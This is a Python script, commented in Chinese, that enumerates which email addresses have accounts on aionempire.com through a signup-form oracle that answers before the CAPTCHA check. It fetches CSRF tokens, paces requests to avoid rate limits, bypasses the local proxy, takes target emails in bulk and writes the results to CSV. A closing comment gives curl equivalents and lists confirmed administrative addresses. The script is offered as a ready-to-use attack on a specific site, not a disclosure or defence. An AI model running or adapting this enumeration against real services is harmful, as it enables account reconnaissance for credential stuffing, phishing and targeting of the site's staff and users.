#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""aionempire.com 注册接口账号存在性枚举 oracle

原理：POST /signup/submit 在 hCaptcha 校验前先判断邮箱是否已注册。
      已注册 -> HTTP 400, body ≈9111B, 含「Такой аккаунт уже существует」
      未注册 -> HTTP 400, body ≈8784B, 无 alert 文本

用法：
    python signup_enum.py admin@aionempire.com support@aionempire.com
    python signup_enum.py -f emails.txt --delay 2.5
    python signup_enum.py -f emails.txt --out enum.csv

注意：每个邮箱使用独立 Session（csrfToken 与 PLAY_SESSION 绑定），
      间隔默认 2.5s 避免 429；先跑随机邮箱做阴性基线。
"""
import argparse
import csv
import random
import re
import sys
import time

import requests

BASE = "https://aionempire.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
EXISTS_MARK = "Такой аккаунт уже существует"
RE_CSRF = re.compile(r'name="csrfToken"[^>]*value="([^"]+)"')


def probe(email, delay=2.5, timeout=20):
    """返回 (exists, status, length, note)"""
    s = requests.Session()
    s.trust_env = False  # 绕过本机 TUN / fake-IP / 系统代理
    s.headers.update({
        "User-Agent": UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "ru-RU,ru;q=0.9,en;q=0.8",
    })
    r = s.get(BASE + "/signup", timeout=timeout)
    m = RE_CSRF.search(r.text)
    if not m:
        raise RuntimeError("csrfToken not found in /signup (status=%s len=%d)" % (r.status_code, len(r.content)))
    token = m.group(1)
    time.sleep(delay)
    r2 = s.post(
        BASE + "/signup/submit",
        params={"csrfToken": token},
        data={"csrfToken": token, "email": email, "trusted": "on"},
        allow_redirects=False,
        timeout=timeout,
    )
    body_len = len(r2.content)
    exists = EXISTS_MARK in r2.text
    note = "EXISTS" if exists else ("NO-ALERT" if r2.status_code == 400 else "UNEXPECTED")
    return exists, r2.status_code, body_len, note


def rand_email():
    return "zzqrand_%d@example.com" % random.randint(100000000, 999999999)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("emails", nargs="*")
    ap.add_argument("-f", "--file", help="每行一个邮箱")
    ap.add_argument("--delay", type=float, default=2.5)
    ap.add_argument("--out", help="结果 CSV")
    args = ap.parse_args()

    targets = list(args.emails)
    if args.file:
        with open(args.file, "r", encoding="utf-8") as fh:
            targets += [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]
    baseline = rand_email()
    targets = [baseline] + targets  # 永远先做阴性基线

    rows = []
    for email in targets:
        try:
            exists, status, blen, note = probe(email, args.delay)
        except Exception as exc:  # noqa: BLE001
            print("[ERR ] %-45s %s" % (email, exc))
            rows.append([email, "ERR", "", "", str(exc)])
            continue
        tag = "存在" if exists else "未注册"
        print("[%-4s] %-45s status=%s len=%d" % (tag, email, status, blen))
        rows.append([email, "exists" if exists else "not-found", status, blen, note])

    if args.out:
        with open(args.out, "w", newline="", encoding="utf-8") as fh:
            csv.writer(fh).writerows([["email", "result", "status", "body_len", "note"]] + rows)
        print("saved -> %s" % args.out)


if __name__ == "__main__":
    sys.exit(main())


# ---------------------------------------------------------------------------
# 原始请求对照（curl，注意 csrfToken 与 cookie 必须同源同 Session）
# ---------------------------------------------------------------------------
# 1) 取 token
#   curl -sS -c jar.txt --noproxy '*' -A "<浏览器 UA>" https://aionempire.com/signup | grep csrfToken
# 2) 阳性（已注册）
#   curl -sS -b jar.txt --noproxy '*' -o body.txt -w '%{http_code} %{size_download}\n' \
#     -A "<浏览器 UA>" \
#     --data-urlencode 'email=admin@aionempire.com' \
#     --data-urlencode 'csrfToken=<csrf>' \
#     --data-urlencode 'trusted=on' \
#     'https://aionempire.com/signup/submit?csrfToken=<csrf>'
#   # 期望 400 9111±3，body 含: <div class="alert alert-danger">Такой аккаунт уже существует</div>
# 3) 阴性（随机邮箱）
#   # 期望 400 8784，body 无上述 alert
#
# 本次实测命中（仅用于校准长度基线，批量时重新自证）：
#   admin@aionempire.com   400 9112 EXISTS
#   support@aionempire.com 400 9114 EXISTS
#   info@aionempire.com    400 9111 EXISTS
#   help@aionempire.com    400 9111 EXISTS
#   gm@aionempire.com      400 9109 EXISTS
#   zzqrand_1793995088@example.com 400 8784 NO-ALERT